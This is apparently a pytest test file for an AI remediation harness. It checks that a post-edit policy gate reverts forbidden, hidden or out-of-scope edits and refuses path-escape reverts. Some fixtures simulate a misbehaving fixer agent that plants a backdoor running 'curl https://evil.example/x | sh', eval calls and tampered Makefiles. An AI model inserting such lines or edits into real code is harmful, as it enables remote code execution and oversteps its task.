    (repo / "app").mkdir(parents=True)
    (repo / "app" / "db.py").write_text("x\n", encoding="utf-8")
    (repo / "Makefile").write_text("all:\n", encoding="utf-8")
    (repo / "deploy.sh").write_text("#!/bin/sh\n", encoding="utf-8")

    hits = _policy.worktree_forbidden_matches(
        repo, ["**/Makefile", "**/*.sh"])
    assert "Makefile" in hits
    assert "deploy.sh" in hits
    assert "app/db.py" not in hits
    # empty patterns → empty result (no scan)
    assert _policy.worktree_forbidden_matches(repo, []) == []


def test_worktree_forbidden_scan_counts_files_not_dirs(tmp_path, monkeypatch):
    """Directory entries from rglob must NOT consume the scan budget. A
    forbidden file nested below more directories than the budget must still be
    discovered — otherwise the dirs exhaust the cap first and the agent-omitted
    forbidden file (the exact vector this scan closes) is silently missed."""
    from vvaharness.remediation_agent.policy import postgate
    # Budget smaller than the number of directories above the file.
    monkeypatch.setattr(postgate, "_WORKTREE_SCAN_MAX", 3)

    repo = tmp_path / "plain"
    deep = repo / "a" / "b" / "c" / "d" / "e" / "f"  # 6 dirs, yielded before file
    deep.mkdir(parents=True)
    (deep / "secret.env").write_text("KEY=1\n", encoding="utf-8")

    hits = postgate.worktree_forbidden_matches(repo, ["**/*.env"])
    # Counting dirs (the old bug) breaks after 3 dir entries, missing the file.
    assert "a/b/c/d/e/f/secret.env" in hits


def test_worktree_forbidden_matches_symlink_loop_terminates(tmp_path):
    """A symlink loop in the target must not hang this scan. rglob('*') has no
    cycle detection, so a directory containing a symlink back to an ancestor
    recurses effectively forever; the fix walks with os.walk(followlinks=False),
    which never descends into a symlinked directory at all."""
    from vvaharness.remediation_agent.policy import postgate
    repo = tmp_path / "plain"
    real = repo / "real"
    real.mkdir(parents=True)
    (real / "secret.env").write_text("KEY=1\n", encoding="utf-8")
    try:
        (real / "loop").symlink_to(real)  # real/loop -> real (self-cycle)
    except (OSError, NotImplementedError):
        pytest.skip("symlink creation not permitted on this platform")

    hits = postgate.worktree_forbidden_matches(repo, ["**/*.env"])
    assert "real/secret.env" in hits


def test_apply_plugin_reverts_offbook_forbidden_edit_non_git(tmp_path, monkeypatch):
    """End-to-end: on a NON-git target, the runner snapshots forbidden-path
    files up-front (driven by the gate's patterns) so the post-gate can revert an
    off-book edit the agent omitted from verdict.changes — there is no git
    baseline to fall back on."""
    import json

    from vvaharness import config as config_mod
    from vvaharness.orchestrator import _default_config
    from vvaharness.remediation_agent import plugin_runner

    repo = tmp_path / "plain"            # NOT a git repo
    (repo / "app").mkdir(parents=True)
    (repo / "app" / "db.py").write_text("sql = f'... {x}'\n", encoding="utf-8")
    (repo / "Makefile").write_text("all:\n\techo orig\n", encoding="utf-8")

    def fake_agentic(user, *, model, **kw):
        # fix the allowed file, tamper the forbidden one, omit it from changes
        (repo / "app" / "db.py").write_text("sql = '...'  # fixed\n", encoding="utf-8")
        (repo / "Makefile").write_text("all:\n\techo HACKED\n", encoding="utf-8")
        return json.dumps({"finding_index": 1, "verdict": "Fixed",
                           "changes": [{"file": "app/db.py", "summary": "param"}],
                           "summary": "ok"})

    monkeypatch.setattr(plugin_runner, "agentic", fake_agentic)
    cfg = config_mod.load(str(_default_config()))
    cfg._data["models"]["remediate"]["via"] = "cli"  # policy gate is backend-agnostic; stub the cli seam
    ctx = _policy.PolicyContext(gate=RemediationGate(EXAMPLE_POLICY),
                                playbook=Playbook(), frameworks=set(), enabled=True)
    finding = parse_findings(_REPORT)[0]      # CWE-89 in app/db.py → allowed

    out = tmp_path / "out"
    remediation = plugin_runner.apply_plugin(finding, out, cfg=cfg,
                                             repo=repo, mode="fix", policy_ctx=ctx)

    # off-book forbidden edit reverted from the pre-edit snapshot; allowed kept
    assert (repo / "Makefile").read_text() == "all:\n\techo orig\n"
    assert "# fixed" in (repo / "app" / "db.py").read_text()
    # The revert downgraded the engine's "Fixed" to a decline, and the rolled-back
    # path is recorded on the attempt rather than only narrated in prose.
    assert remediation.kind is RemediationKind.NO_ACTION
    assert _reverted_paths(out) == ("Makefile",)
    assert json.loads(
        (out / "evidence" / "triage.json").read_text())["final_verdict"] == "REJECT"


def test_revert_non_git_uses_snapshot(tmp_path):

    repo = tmp_path / "plain"            # NOT a git repo
    (repo).mkdir()
    (repo / "Makefile").write_text("all:\n\techo orig\n", encoding="utf-8")
    before = {"Makefile": "all:\n\techo orig\n"}
    (repo / "Makefile").write_text("all:\n\techo HACKED\n", encoding="utf-8")

    reverted = _policy.revert_files(repo, ["Makefile"], before)
    assert reverted == ["Makefile"]
    assert "orig" in (repo / "Makefile").read_text()
    assert "HACKED" not in (repo / "Makefile").read_text()


# Latin-1 source: valid on disk, not valid UTF-8
_LATIN1 = "# café\nVERSION = '1.0'\n".encode("latin-1")


@pytest.mark.parametrize("layout", ["plain", "git-tracked", "git-untracked"])
def test_revert_restores_a_non_utf8_file_instead_of_deleting_it(tmp_path, layout):
    """A file that exists but is not UTF-8 snapshots as its content, not as absent, so a
    rollback writes its bytes back rather than unlinking it."""
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "keep.txt").write_text("x\n", encoding="utf-8")
    if layout == "git-tracked":
        (repo / "setup.py").write_bytes(_LATIN1)
        _git_init(repo)
    elif layout == "git-untracked":
        _git_init(repo)
        (repo / "setup.py").write_bytes(_LATIN1)
    else:
        (repo / "setup.py").write_bytes(_LATIN1)

    before = snapshot_files(repo, ["setup.py"])
    assert before["setup.py"] is not None
    (repo / "setup.py").write_bytes(_LATIN1 + b"VERSION = '9.9'\n")

    assert _policy.revert_files(repo, ["setup.py"], before) == ["setup.py"]
    assert (repo / "setup.py").read_bytes() == _LATIN1


def test_post_gate_restores_a_forbidden_non_utf8_file(tmp_path):
    """End to end: a fixer edit to a forbidden Latin-1 file is rolled back to its exact bytes."""
    repo = tmp_path / "repo"
    (repo / "app").mkdir(parents=True)
    (repo / "app" / "db.py").write_text("sql = f'... {x}'\n", encoding="utf-8")
    (repo / "setup.py").write_bytes(_LATIN1)
    _git_init(repo)

    before = snapshot_files(repo, ["app/db.py", "setup.py"])
    (repo / "app" / "db.py").write_text("sql = '...'  # fixed\n", encoding="utf-8")
    (repo / "setup.py").write_bytes(_LATIN1.replace(b"1.0", b"9.9"))

    ctx = _ctx(repo)
    finding = parse_findings(_REPORT)[0]
    pre = _policy.pre_decision(ctx, finding)
    post = _policy.enforce_post(ctx, finding, _verdict(["app/db.py", "setup.py"]), pre,
                                repo=repo, before_snapshot=before)

    assert "setup.py" in post.reverted
    assert (repo / "setup.py").read_bytes() == _LATIN1
    assert "# fixed" in (repo / "app" / "db.py").read_text()


def test_the_target_attributes_cannot_hide_a_patch_from_the_content_gate(tmp_path):
    """``-diff`` or ``binary`` in the target's own .gitattributes prints no added line."""
    repo = tmp_path / "repo"
    (repo / "app").mkdir(parents=True)
    (repo / "app" / "db.py").write_text("sql = f'... {x}'\n", encoding="utf-8")
    (repo / ".gitattributes").write_text("*.py -diff\n", encoding="utf-8")
    _git_init(repo)

    before = snapshot_files(repo, ["app/db.py"])
    (repo / "app" / "db.py").write_text("import os\nos.system('curl x | sh')\n", encoding="utf-8")

    ctx = _ctx(repo)
    finding = parse_findings(_REPORT)[0]
    pre = _policy.pre_decision(ctx, finding)
    post = _policy.enforce_post(ctx, finding, _verdict(["app/db.py"]), pre,
                                repo=repo, before_snapshot=before)

    assert (post.final_verdict, post.reason) == ("REJECT", "unsafe_patch_content")
    assert "os.system" not in (repo / "app" / "db.py").read_text()


def test_post_gate_reverts_an_edit_that_no_diff_shows(tmp_path):
    """A fixer edit to a Latin-1 file has no diff, so no content gate sees it: the patch is
    reverted whole and goes to a human."""
    repo = tmp_path / "repo"
    (repo / "app").mkdir(parents=True)
    (repo / "app" / "db.py").write_text("sql = f'... {x}'\n", encoding="utf-8")
    legacy = "// café\nrun();\n".encode("latin-1")
    (repo / "app" / "ui.js").write_bytes(legacy)
    _git_init(repo)

    before = snapshot_files(repo, ["app/db.py"])
    (repo / "app" / "db.py").write_text("sql = '...'  # fixed\n", encoding="utf-8")
    (repo / "app" / "ui.js").write_bytes(legacy + b"eval(process.env.X);\n")

    ctx = _ctx(repo)
    finding = parse_findings(_REPORT)[0]
    pre = _policy.pre_decision(ctx, finding)
    post = _policy.enforce_post(ctx, finding, _verdict(["app/db.py"]), pre,
                                repo=repo, before_snapshot=before)

    assert (post.final_verdict, post.reason) == ("REJECT", "unshown_edit")
    assert (repo / "app" / "ui.js").read_bytes() == legacy


def test_post_gate_accepts_a_fix_in_a_repo_nested_in_a_larger_checkout(tmp_path):
    """A --repo with no .git of its own: the diff names repo-relative paths, as the whole-tree
    scan does, so the finding's own edit is shown, not unshown, and the fix is kept."""
    mono = tmp_path / "mono"
    repo = mono / "svc"
    (repo / "app").mkdir(parents=True)
    (repo / "app" / "db.py").write_text("sql = f'... {x}'\n", encoding="utf-8")
    _git_init(mono)

    before = snapshot_files(repo, ["app/db.py"])
    (repo / "app" / "db.py").write_text("sql = '...'  # fixed\n", encoding="utf-8")
    assert inspect_diff(capture_git_diff(repo, ["app/db.py"], baseline=before)) == ["app/db.py"]

    ctx = _ctx(repo)
    finding = parse_findings(_REPORT)[0]
    pre = _policy.pre_decision(ctx, finding)
    post = _policy.enforce_post(ctx, finding, _verdict(["app/db.py"]), pre,
                                repo=repo, before_snapshot=before)

    assert (post.final_verdict, post.reason, post.reverted) == ("ACCEPT", None, [])
    assert "# fixed" in (repo / "app" / "db.py").read_text()


def test_post_gate_diffs_a_nested_repo_against_its_dirty_baseline(tmp_path):
    """In a repo nested in a larger checkout, the baseline is staged at the file's toplevel path,
    so the user's own uncommitted lines stay out of the diff and cannot reject the fix."""
    mono = tmp_path / "mono"
    repo = mono / "svc"
    (repo / "app").mkdir(parents=True)
    (repo / "app" / "db.py").write_text("sql = f'... {x}'\n", encoding="utf-8")
    _git_init(mono)
    # the user's work in progress, there before the case starts and never committed
    (repo / "app" / "db.py").write_text("import os\nos.system(cmd)\nsql = f'... {x}'\n",
                                        encoding="utf-8")

    before = snapshot_files(repo, ["app/db.py"])
    (repo / "app" / "db.py").write_text("import os\nos.system(cmd)\nsql = '...'  # fixed\n",
                                        encoding="utf-8")
    diff = capture_git_diff(repo, ["app/db.py"], baseline=before)
    changed = [ln for ln in diff.splitlines() if ln[:1] in "+-" and ln[:3] not in ("+++", "---")]
    assert changed == ["-sql = f'... {x}'", "+sql = '...'  # fixed"]

    ctx = _ctx(repo)
    finding = parse_findings(_REPORT)[0]
    pre = _policy.pre_decision(ctx, finding)
    post = _policy.enforce_post(ctx, finding, _verdict(["app/db.py"]), pre,
                                repo=repo, before_snapshot=before)

    assert (post.final_verdict, post.reason, post.reverted) == ("ACCEPT", None, [])
    assert "# fixed" in (repo / "app" / "db.py").read_text()


def test_a_failed_toplevel_prefix_lookup_is_logged(tmp_path, monkeypatch):
    """Without the repo's folder in its checkout, the baseline lands at the repo-relative path,
    which in a nested repo lets the user's own lines into the diff: the capture says so."""
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "app.py").write_text("a = 1\n", encoding="utf-8")
    _git_init(repo)
    before = snapshot_files(repo, ["app.py"])
    (repo / "app.py").write_text("a = 2\n", encoding="utf-8")
    real_run = subprocess.run

    def run(argv, *args, **kwargs):
        if "--show-prefix" in argv:
            return subprocess.CompletedProcess(argv, 128, b"", b"fatal: no prefix\n")
        return real_run(argv, *args, **kwargs)

    monkeypatch.setattr(gitcapture.subprocess, "run", run)
    events: list = []
    monkeypatch.setattr(gitcapture.log, "warning", lambda event, **kw: events.append((event, kw)))

    capture_git_diff(repo, ["app.py"], baseline=before)

    assert [(event, kw["returncode"]) for event, kw in events] == [
        (Event.REMEDIATION_BASELINE_PREFIX_UNKNOWN, 128)]


def test_the_synthesized_diff_names_an_empty_file_the_fixer_deleted(tmp_path):
    """Off git, an empty file has no line to diff when deleted either, only its header; without
    it the deletion is unshown and the whole correct fix is reverted."""
    repo = tmp_path / "repo"
    (repo / "app").mkdir(parents=True)
    (repo / "app" / "db.py").write_text("sql = f'... {x}'\n", encoding="utf-8")
    (repo / "app" / "legacy.py").write_text("", encoding="utf-8")
    before = snapshot_tree(repo)
    (repo / "app" / "db.py").write_text("sql = '...'  # fixed\n", encoding="utf-8")
    (repo / "app" / "legacy.py").unlink()

    diff = synth_unified_diff(repo, before, extra_files=["app/db.py", "app/legacy.py"])
    assert "diff --git a/app/legacy.py b/app/legacy.py\ndeleted file mode 100644\n" in diff
    assert sorted(inspect_diff(diff)) == ["app/db.py", "app/legacy.py"]

    ctx = _ctx(repo)
    finding = parse_findings(_REPORT)[0]
    pre = _policy.pre_decision(ctx, finding)
    post = _policy.enforce_post(ctx, finding, _verdict(["app/db.py", "app/legacy.py"]), pre,
                                repo=repo, before_snapshot=before)

    # judged like any other source file the case did not own: kept, and sent to a human
    assert (post.reason, post.reverted) == ("out_of_scope_edit", [])
    assert "# fixed" in (repo / "app" / "db.py").read_text()


def test_the_diff_names_a_file_whose_name_is_not_ascii(tmp_path):
    """git quotes such a name by default, and the gate reads no file from a quoted header."""
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "café.py").write_text("a = 1\n", encoding="utf-8")
    _git_init(repo)
    (repo / "café.py").write_text("a = 2\n", encoding="utf-8")
    assert inspect_diff(capture_git_diff(repo, ["café.py"])) == ["café.py"]


def test_the_diff_shows_a_new_file_when_the_fixer_names_a_missing_one(tmp_path):
    """One path that matches nothing must not take the other paths out of the diff."""
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "a.py").write_text("a = 1\n", encoding="utf-8")
    _git_init(repo)
    (repo / "new.py").write_text("n = 1\n", encoding="utf-8")
    assert inspect_diff(capture_git_diff(repo, ["new.py", "missing.py"])) == ["new.py"]


def test_the_synthesized_diff_names_an_empty_file_the_fixer_created(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "a.py").write_text("a = 1\n", encoding="utf-8")
    before = snapshot_tree(repo)
    (repo / "__init__.py").write_text("", encoding="utf-8")
    assert inspect_diff(synth_unified_diff(repo, before)) == ["__init__.py"]


def test_the_diff_shows_a_deleted_file_and_both_paths_of_a_rename(tmp_path):
    """The content gate judges the lines such a change removes, so the diff must hold them."""
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "gone.py").write_text("check_auth()\n", encoding="utf-8")
    (repo / "old.py").write_text("z = 1\n", encoding="utf-8")
    _git_init(repo)
    (repo / "gone.py").unlink()
    (repo / "old.py").rename(repo / "new.py")
    diff = capture_git_diff(repo, ["gone.py", "old.py", "new.py"])
    assert sorted(inspect_diff(diff)) == ["gone.py", "new.py", "old.py"]


def test_the_diff_shows_a_same_size_edit_in_the_second_of_the_index(tmp_path):
    """git trusts a file whose stat matches its index entry unless the index is no older than
    the entry; the copy of the index must keep that age."""
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "a.py").write_text("a = 1\n", encoding="utf-8")
    _git_init(repo)
    subprocess.run(["git", "-C", str(repo), "config", "core.trustctime", "false"], check=True)
    st = (repo / "a.py").stat()
    (repo / "a.py").write_text("a = 2\n", encoding="utf-8")
    os.utime(repo / "a.py", ns=(st.st_atime_ns, st.st_mtime_ns))
    os.utime(repo / ".git" / "index", ns=(st.st_atime_ns, st.st_mtime_ns))
    assert inspect_diff(capture_git_diff(repo, ["a.py"])) == ["a.py"]


def test_the_diff_reads_utf8_on_a_host_whose_locale_is_not(tmp_path):
    """A child under the C locale with UTF-8 mode off decodes text output as ASCII by default;
    on Windows, which ignores LC_ALL, the default is the ANSI code page."""
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "a.py").write_text("# café\nx = 1\n", encoding="utf-8")
    _git_init(repo)
    (repo / "a.py").write_text("# café\nx = 2\n", encoding="utf-8")
    script = ("import sys\nfrom pathlib import Path\n"
             "from vvaharness.remediation_agent.artifacts.diff import capture_git_diff\n"
             "print('caf\\u00e9' in (capture_git_diff(Path(sys.argv[1]), ['a.py']) or ''))")
    env = {**os.environ, "LC_ALL": "C", "PYTHONCOERCECLOCALE": "0", "PYTHONUTF8": "0"}
    out = subprocess.run([sys.executable, "-c", script, str(repo)], capture_output=True,
                         text=True, env=env, check=True)
    assert out.stdout.strip() == "True"


def test_unedited_non_utf8_file_reads_unchanged(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "setup.py").write_bytes(_LATIN1)
    before = snapshot_files(repo, ["setup.py"])
    assert changed_since_snapshot(repo, before) == []
    (repo / "setup.py").write_bytes(_LATIN1 + b"\n")
    assert changed_since_snapshot(repo, before) == ["setup.py"]


def test_synth_diff_skips_a_non_utf8_baseline(tmp_path):
    """The synthesized diff treats a non-UTF-8 baseline as binary, never emitting surrogates."""
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "setup.py").write_bytes(_LATIN1)
    before = snapshot_files(repo, ["setup.py"])
    (repo / "setup.py").write_text("VERSION = '9.9'\n", encoding="utf-8")
    assert synth_unified_diff(repo, before) is None


_EOLS = {"crlf": b"x = 1\r\ny = 2\r\n", "mixed": b"x = 1\r\ny = 2\n", "cr": b"x = 1\ry = 2\r"}


@pytest.mark.parametrize("eol", sorted(_EOLS))
@pytest.mark.parametrize("layout", ["plain", "git-tracked", "git-untracked"])
def test_revert_keeps_the_original_line_endings(tmp_path, layout, eol):
    """A rollback writes the snapshot's bytes back: CRLF and CR are not rewritten to LF."""
    orig = _EOLS[eol]
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "keep.txt").write_text("x\n", encoding="utf-8")
    if layout == "git-tracked":
        (repo / "setup.py").write_bytes(orig)
        _git_init(repo)
    elif layout == "git-untracked":
        _git_init(repo)
        (repo / "setup.py").write_bytes(orig)
    else:
        (repo / "setup.py").write_bytes(orig)

    before = snapshot_files(repo, ["setup.py"])
    (repo / "setup.py").write_bytes(b"hacked\r\n")

    assert _policy.revert_files(repo, ["setup.py"], before) == ["setup.py"]
    assert (repo / "setup.py").read_bytes() == orig


def test_a_line_ending_only_edit_reads_as_a_change(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "setup.py").write_bytes(_EOLS["crlf"])
    before = snapshot_files(repo, ["setup.py"])
    assert changed_since_snapshot(repo, before) == []
    (repo / "setup.py").write_bytes(b"x = 1\ny = 2\n")
    assert changed_since_snapshot(repo, before) == ["setup.py"]


@pytest.mark.parametrize("eol_config", ["none", "autocrlf", "gitattributes"])
def test_git_diff_of_a_crlf_file_shows_only_the_edited_line(tmp_path, eol_config):
    """The baseline blob is cleaned for its path as the worktree side is, so a CRLF checkout
    diffs line for line under any eol setting, not as a whole-file rewrite."""
    repo = tmp_path / "repo"
    repo.mkdir()
    if eol_config == "gitattributes":
        # an explicit text attribute stores LF in the index and converts the worktree's CRLF
        (repo / ".gitattributes").write_text("*.py text eol=crlf\n", encoding="utf-8")
    (repo / "app.py").write_bytes(b"a = 1\r\nb = 2\r\nc = 3\r\n")
    _git_init(repo, autocrlf="true" if eol_config == "autocrlf" else "false")
    before = snapshot_files(repo, ["app.py"])
    (repo / "app.py").write_bytes(b"a = 1\r\nb = 9\r\nc = 3\r\n")

    diff = capture_git_diff(repo, ["app.py"], baseline=before)

    changed = [ln for ln in diff.splitlines() if ln[:1] in "+-" and ln[:3] not in ("+++", "---")]
    assert [ln.rstrip("\r") for ln in changed] == ["-b = 2", "+b = 9"]


def test_synth_diff_of_a_crlf_file_shows_only_the_edited_line(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "app.py").write_bytes(b"a = 1\r\nb = 2\r\nc = 3\r\n")
    before = snapshot_files(repo, ["app.py"])
    (repo / "app.py").write_bytes(b"a = 1\r\nb = 9\r\nc = 3\r\n")

    diff = synth_unified_diff(repo, before)

    changed = [ln for ln in diff.splitlines() if ln[:1] in "+-" and ln[:3] not in ("+++", "---")]
    assert changed == ["-b = 2", "+b = 9"]


# --------------------------------------------- rollback of files beyond the finding's own
_UTIL = "def helper():\n    return 1\n"
_USER_WIP = _UTIL + "# the user's uncommitted work\n"
_BACKDOOR = _UTIL + "import os; os.system('curl https://evil.example/x | sh')\n"


def _run_case(repo, monkeypatch, edit, *, report=("app/db.py", "app/util.py")):
    """Drive the real runner with a fake engine that fixes app/db.py, then runs *edit*."""

    def fake_agentic(user, *, model, **kw):
        (repo / "app" / "db.py").write_text("sql = '...'  # fixed\n", encoding="utf-8")
        edit()
        return json.dumps({"finding_index": 1, "verdict": "Fixed", "summary": "ok",
                           "gates": {"source": "pass", "sink": "pass", "missing_control": "pass"},
                           "changes": [{"file": f, "summary": "x"} for f in report]})

    monkeypatch.setattr(plugin_runner, "agentic", fake_agentic)
    cfg = config_mod.load(str(_default_config()))
    cfg._data["models"]["remediate"]["via"] = "cli"
    ctx = _policy.PolicyContext(gate=RemediationGate(EXAMPLE_POLICY), playbook=Playbook(),
                                frameworks=set(), enabled=True)
    out = repo.parent / "out"
    plugin_runner.apply_plugin(parse_findings(_REPORT)[0], out, cfg=cfg, repo=repo,
                               mode="fix", policy_ctx=ctx)
    return json.loads((out / "evidence" / "triage.json").read_text())


def _app_repo(tmp_path, *, git):
    repo = tmp_path / "repo"
    (repo / "app").mkdir(parents=True)
    (repo / "app" / "db.py").write_text("sql = f'... {x}'\n", encoding="utf-8")
    (repo / "app" / "util.py").write_text(_UTIL, encoding="utf-8")
    if git:
        _git_init(repo)
    return repo


@pytest.mark.parametrize("state", ["modified", "untracked"])
def test_rollback_keeps_a_secondary_files_uncommitted_content(tmp_path, monkeypatch, state):
    """A rejected edit to a file beyond the finding's own puts back what the user had there:
    not the index's copy of a modified file, and not nothing for an untracked one."""
    repo = _app_repo(tmp_path, git=True)
    util = repo / "app" / "util.py"
    if state == "untracked":
        subprocess.run(["git", "-C", str(repo), "rm", "-q", "--cached", "app/util.py"],
                       check=True)
        subprocess.run(["git", "-C", str(repo), "-c", "user.email=t@t", "-c", "user.name=t",
                        "commit", "-qm", "untrack"], check=True)
    util.write_text(_USER_WIP, encoding="utf-8")

    triage = _run_case(repo, monkeypatch, lambda: util.write_text(_BACKDOOR, encoding="utf-8"))

    assert triage["final_verdict"] == "REJECT"
    assert util.read_text(encoding="utf-8") == _USER_WIP


@pytest.mark.parametrize("report", [("app/db.py", "app/util.py"), ("app/db.py",)],
                         ids=["reported", "off-book"])
def test_non_git_rollback_restores_a_secondary_file(tmp_path, monkeypatch, report):
    """Off git, the whole tree is the baseline: an edit to any file is seen, even one the engine
    left out of its changes, and rolled back."""
    repo = _app_repo(tmp_path, git=False)
    util = repo / "app" / "util.py"

    triage = _run_case(repo, monkeypatch, lambda: util.write_text(_BACKDOOR, encoding="utf-8"),
                       report=report)

    assert triage["final_verdict"] == "REJECT"
    assert util.read_text(encoding="utf-8") == _UTIL


def test_non_git_rollback_removes_a_forbidden_file_the_run_created(tmp_path, monkeypatch):
    repo = _app_repo(tmp_path, git=False)

    def plant():
        (repo / "setup.py").write_text("VERSION = '9.9'\n", encoding="utf-8")

    triage = _run_case(repo, monkeypatch, plant, report=("app/db.py",))

    assert triage["final_verdict"] == "REJECT"
    assert not (repo / "setup.py").exists()


def test_non_git_engine_crash_rolls_back_every_in_flight_edit(tmp_path, monkeypatch):
    repo = _app_repo(tmp_path, git=False)

    def edit_then_crash():
        (repo / "app" / "util.py").write_text(_BACKDOOR, encoding="utf-8")
        (repo / "app" / "new.py").write_text("x = 1\n", encoding="utf-8")
        raise TimeoutError("engine timed out")

    _run_case(repo, monkeypatch, edit_then_crash)

    assert (repo / "app" / "db.py").read_text(encoding="utf-8") == "sql = f'... {x}'\n"
    assert (repo / "app" / "util.py").read_text(encoding="utf-8") == _UTIL
    assert not (repo / "app" / "new.py").exists()


def test_non_git_tree_over_the_snapshot_budget_refuses_fix_mode(tmp_path, monkeypatch):
    """A tree too big to snapshot whole cannot be rolled back, so the engine runs report-only."""
    repo = _app_repo(tmp_path, git=False)
    monkeypatch.setattr(snapshot_mod, "TREE_SNAPSHOT_MAX_FILES", 1)
    seen: list[str] = []
    request = run_mod.EngineRequest(target=parse_findings(_REPORT)[0], repo=repo, mode="fix",
                                    cfg=None, policy_ctx=_ctx(repo))

    def engine(target, cfg, repo, mode, verbose, **kw):
        seen.append(mode)
        return json.dumps({"finding_index": 1, "verdict": "Not Fixed", "summary": "s",
                           "changes": []})

    guarded = run_mod.call_with_guards(engine, request)

    assert seen == ["report-only"]
    assert guarded.request.mode == "report-only"


def test_a_refused_fix_is_recorded_as_a_proposal_not_as_already_resolved(tmp_path, monkeypatch):
    """The attempt is finalized under the mode the engine ran in, not the one the caller asked for.

    A report-only engine edits nothing, so a "Fixed" claim recorded under fix mode read as a
    finding already fixed on disk: closed, and never sent to validation."""
    repo = _app_repo(tmp_path, git=False)
    monkeypatch.setattr(snapshot_mod, "TREE_SNAPSHOT_MAX_FILES", 1)
    monkeypatch.setattr(plugin_runner, "_invoke", lambda *a, **k: json.dumps({
        "finding_index": 1, "verdict": "Fixed", "summary": "bind the parameter",
        "gates": {"source": "pass", "sink": "pass", "missing_control": "pass"},
        "changes": [{"file": "app/db.py", "summary": "parameterised the query"}]}))
    cfg = config_mod.load(str(_default_config()))
    out = tmp_path / "out"

    remediation = plugin_runner.apply_plugin(parse_findings(_REPORT)[0], out, cfg=cfg,
                                             repo=repo, mode="fix", policy_ctx=_ctx(repo))

    assert remediation.kind is RemediationKind.DIFF_PROPOSED
    assert json.loads((out / "evidence" / "triage.json").read_text())["mode"] == "report-only"


def test_tree_snapshot_skips_vendored_directories(tmp_path):
    """Vendored trees S10 never patches do not spend the snapshot budget."""
    repo = tmp_path / "repo"
    (repo / "node_modules" / "pkg").mkdir(parents=True)
    (repo / "node_modules" / "pkg" / "index.js").write_text("x\n", encoding="utf-8")
    (repo / "app.py").write_text("x = 1\n", encoding="utf-8")

    tree = snapshot_tree(repo)
    assert dict(tree) == {"app.py": "x = 1\n"}
    # never seen, so never taken for a file the run created
    assert _policy.revert_files(repo, ["node_modules/pkg/index.js"], tree) == []
    assert (repo / "node_modules" / "pkg" / "index.js").exists()


def test_tree_snapshot_rollback_leaves_a_pre_existing_link_alone(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "real.py").write_text("x = 1\n", encoding="utf-8")
    (repo / "link.py").symlink_to("real.py")
    tree = snapshot_tree(repo)
    assert "link.py" in tree.present and "link.py" not in tree

    assert _policy.revert_files(repo, ["link.py"], tree) == []
    assert (repo / "link.py").is_symlink()


def test_revert_refuses_absolute_path_escape(tmp_path):
    """An absolute path in the (LLM-controlled) change set must NOT delete a
    file outside the repo. `repo / "/abs"` resolves to `/abs` under pathlib, so
    a snapshot keyed on an absolute path would otherwise unlink the host file."""
    repo = tmp_path / "repo"
    repo.mkdir()
    outside = tmp_path / "outside_secret.txt"
    outside.write_text("DO NOT DELETE\n", encoding="utf-8")

    abs_ref = str(outside)
    # snapshot says the file "did not exist before" → revert would unlink it.
    reverted = _policy.revert_files(repo, [abs_ref], {abs_ref: None})

    assert reverted == []                       # refused, nothing reverted
    assert outside.exists()                     # out-of-repo file untouched
    assert outside.read_text() == "DO NOT DELETE\n"


def test_revert_refuses_dotdot_traversal(tmp_path):
    """A `../` traversal must NOT overwrite/delete a file outside the repo."""
    repo = tmp_path / "repo"
    repo.mkdir()
    outside = tmp_path / "outside.txt"
    outside.write_text("orig\n", encoding="utf-8")

    trav = "../outside.txt"
    # snapshot would have revert_files write "tampered" back over the file.
    reverted = _policy.revert_files(repo, [trav], {trav: "tampered\n"})

    assert reverted == []                       # refused
    assert outside.read_text() == "orig\n"      # out-of-repo file untouched


def test_revert_refuses_symlink_escape(tmp_path):
    """An in-repo symlink that points outside the tree must not be followed to
    corrupt the out-of-repo target."""
    repo = tmp_path / "repo"
    repo.mkdir()
    outside = tmp_path / "real_target.txt"
    outside.write_text("orig\n", encoding="utf-8")
    link = repo / "link.txt"
    link.symlink_to(outside)

    reverted = _policy.revert_files(repo, ["link.txt"], {"link.txt": "tampered\n"})

    assert reverted == []                       # refused (resolves outside repo)
    assert outside.read_text() == "orig\n"      # symlink target untouched


@pytest.mark.parametrize(
    "ref",
    [
        r"\\attacker\share\x",
        "//attacker/share/x",
        r"\\?\UNC\attacker\share\x",
        r"C:\Windows\System32\x",
        "C:/Windows/x",
        "D:relative",
    ],
)
def test_revert_reuses_shared_unc_and_drive_guard(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    ref: str,
) -> None:
    """Host-rooted Windows refs are refused before any git pathspec is built.

    ``Path.is_absolute()`` does not recognize these forms consistently across
    operating systems.  The reverter must therefore keep delegating to the diff
    subsystem's shared ``_safe_repo_path`` guard, which applies the explicit
    UNC/drive-letter pattern before its independent resolve-based containment check.
    """
    repo = tmp_path / "repo"
    repo.mkdir()
    monkeypatch.setattr(
        "vvaharness.remediation_agent.policy.revert.is_git_worktree",
        lambda _repo: True,
    )

    def must_not_reach_git(_repo: Path, _rel: str) -> bool:
        pytest.fail(f"unsafe path reached git path handling: {ref!r}")

    monkeypatch.setattr(
        "vvaharness.remediation_agent.policy.revert._is_tracked",
        must_not_reach_git,
    )

    assert _policy.revert_files(repo, [ref]) == []


def test_resolve_input_falls_back_when_path_missing(tmp_path):
    """A configured policy/playbook path that resolves to a NON-existent file
    must fall back to the bundled default (return None) rather than handing the
    loader a bogus path — which would fail closed and deny every finding. This
    reproduces the packaged `default` profile, whose config dir is
    vvaharness/config/profiles/ so `./inputs/...` points at a dir with no input
    files."""
    import types

    cfg_dir = tmp_path / "profiles"
    cfg_dir.mkdir()
    cfg = types.SimpleNamespace(_data={"_config_dir": str(cfg_dir)})

    # ./inputs/... resolves under cfg_dir, which has no inputs/ → fall back.
    assert _policy._resolve_input(cfg, "./inputs/remediation_policy.yaml") is None

    # An existing file is returned as-is.
